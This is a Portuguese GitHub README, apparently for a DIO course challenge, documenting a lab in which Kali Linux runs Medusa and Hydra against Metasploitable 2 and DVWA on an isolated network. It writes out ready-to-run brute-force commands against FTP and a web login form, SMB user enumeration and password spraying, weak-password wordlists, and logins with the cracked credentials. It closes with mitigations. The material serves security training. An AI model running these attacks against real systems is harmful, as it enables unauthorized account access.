# 🔐 Força Bruta em Ambientes Controlados com Kali Linux + Medusa

> Projeto desenvolvido para o desafio da **DIO**, demonstrando na prática ataques de força bruta contra serviços FTP, HTTP (DVWA) e SMB, em um laboratório isolado e exclusivamente educacional.

---

## ⚠️ Aviso Legal

Este conteúdo é destinado **exclusivamente** a fins educacionais e de conscientização em segurança da informação. Todos os testes foram realizados em máquinas virtuais locais, em rede `host-only`, sem exposição à internet. O uso dessas técnicas contra sistemas sem autorização prévia é **crime**.

---

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços: **FTP**, **Web** e **SMB**
- Utilizar o **Kali Linux** e a ferramenta **Medusa** em ambiente controlado
- Diferenciar força bruta tradicional de **password spraying**
- Documentar processos técnicos de forma clara e estruturada
- Reconhecer vulnerabilidades comuns e propor **medidas de mitigação**
- Usar o **GitHub** como portfólio técnico

---

## 🖥️ Arquitetura do Ambiente

| Máquina | Função | IP | Observação |
|---|---|---|---|
| Kali Linux | Atacante | `192.168.56.10` | Ferramentas: Medusa, Hydra, Nmap, smbclient |
| Metasploitable 2 | Alvo | `192.168.56.11` | Serviços vulneráveis: FTP, HTTP/DVWA, SMB |

**Rede:** VirtualBox Host-Only (`vboxnet0`), isolada da rede física.

---

## 🛠️ Pré-requisitos

- [VirtualBox](https://www.virtualbox.org/) instalado
- VM **Kali Linux**
- VM **Metasploitable 2**
- Conhecimentos básicos de Linux e redes

---

## ⚙️ Preparação do Ambiente

1. Criar a rede Host-Only no VirtualBox:
   - `Arquivo → Ferramentas → Gerenciador de Rede Host-Only`
   - Faixa `192.168.56.0/24`

2. Conectar as duas VMs a essa rede.

3. Descobrir o IP do alvo a partir do Kali:

```bash
sudo nmap -sn 192.168.56.0/24
```

4. Validar conectividade:

```bash
ping -c 3 192.168.56.11
```

---

## 📂 Wordlists Utilizadas

Foram criadas wordlists simples para demonstrar a lógica de tentativa e erro.

### `wordlists/usuarios.txt`

```txt
admin
root
msfadmin
ftpuser
anonymous
test
```

### `wordlists/senhas.txt`

```txt
123456
password
admin
root
12345678
qwerty
msfadmin
```

### `wordlists/spray_senha.txt`

```txt
password123
```

---

## ⚔️ Cenário 1 — Força Bruta em FTP

### Comando utilizado

```bash
medusa -h 192.168.56.11 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 5 -F
```

| Parâmetro | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Lista de usuários |
| `-P` | Lista de senhas |
| `-M ftp` | Módulo FTP |
| `-t 5` | 5 threads paralelas |
| `-F` | Para no primeiro sucesso |

### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.11 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação

```bash
ftp 192.168.56.11
# login: msfadmin
# senha: msfadmin
```

> ✅ Evidência: `./images/02-ftp-attack.png`

---

## ⚔️ Cenário 2 — Ataque em Formulário Web (DVWA)

### Configuração do DVWA

- Acessar: `http://192.168.56.11/dvwa/`
- Login padrão: `admin` / `password`
- Ajustar a segurança para **Low**

### Comando com Medusa (módulo HTTP)

```bash
medusa -h 192.168.56.11 -u admin -P wordlists/senhas.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=admin&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 3 -F
```

### Alternativa com Hydra (comparação de ferramentas)

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.56.11 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

### Resultado

```
ACCOUNT FOUND: [http] Host: 192.168.56.11 User: admin Password: password [SUCCESS]
```

> ✅ Evidência: `./images/03-dvwa-attack.png`

---

## ⚔️ Cenário 3 — Password Spraying em SMB

### 3.1 Enumeração de usuários

```bash
enum4linux -U 192.168.56.11
```

Alternativa com Nmap:

```bash
nmap -p 445 --script=smb-enum-users 192.168.56.11
```

### 3.2 Password spraying com Medusa

```bash
medusa -h 192.168.56.11 -U wordlists/usuarios.txt -P wordlists/spray_senha.txt -M smbnt -t 3 -F
```

### 3.3 Validação do acesso via smbclient

```bash
smbclient -L //192.168.56.11 -U msfadmin%msfadmin
```

```bash
smbclient //192.168.56.11/tmp -U msfadmin%msfadmin
```

> ✅ Evidência: `./images/04-smb-spraying.png` e `./images/05-smbclient-access.png`

---

## 🛡️ Medidas de Mitigação

| Vulnerabilidade identificada | Medida de mitigação |
|---|---|
| Senhas fracas e previsíveis | Política de senhas fortes (mínimo 12 caracteres, com complexidade) |
| Sem bloqueio de conta | **Account lockout** após 3–5 tentativas falhas |
| Sem segundo fator de autenticação | Implementação de **MFA** |
| Enumeração de usuários SMB | Restringir listagem de contas e desativar serviços desnecessários |
| Ausência de limite de requisições | **Rate limiting** e monitoramento de logs |
| Serviços legados expostos | Atualização de versões e segmentação de rede |

---

## 📁 Estrutura do Repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── spray_senha.txt
├── scripts/
│   ├── setup-lab.sh
│   └── run-attacks.sh
├── images/
│   ├── 01-topologia-rede.png
│   ├── 02-ftp-attack.png
│   ├── 03-dvwa-attack.png
│   ├── 04-smb-spraying.png
│   └── 05-smbclient-access.png
└── docs/
    └── mitigacoes.md
```

---

## 🔁 Como Reproduzir

1. Clone o repositório:

```bash
git clone https://github.com/seu-usuario/seu-repositorio.git
```

2. Configure as VMs conforme a seção **Preparação do Ambiente**.

3. Execute os ataques usando os comandos documentados acima.

4. Capture as evidências e substitua as imagens na pasta `/images`.

---

## 💡 Conclusão

Este projeto demonstrou, na prática, como credenciais fracas e configurações inadequadas permitem a um atacante comprometer serviços como FTP, HTTP e SMB por meio de força bruta. A ferramenta Medusa se mostrou eficiente para ataques paralelos, enquanto o Hydra apresentou maior flexibilidade em formulários web.

A principal lição é que ferramentas clássicas continuam relevantes mesmo com o avanço da IA e do MFA: a segurança começa por políticas básicas bem aplicadas, como senhas fortes, bloqueio de contas e monitoramento contínuo.

---

## 📚 Referências

- [Kali Linux](https://www.kali.org/)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://dvwa.co.uk/)
- Documentação do Medusa: `man medusa`
- Documentação do Hydra: `man hydra`

---

## 📜 Licença

Este projeto é disponibilizado apenas para fins educacionais. O uso indevido das técnicas apresentadas é de total responsabilidade do usuário.
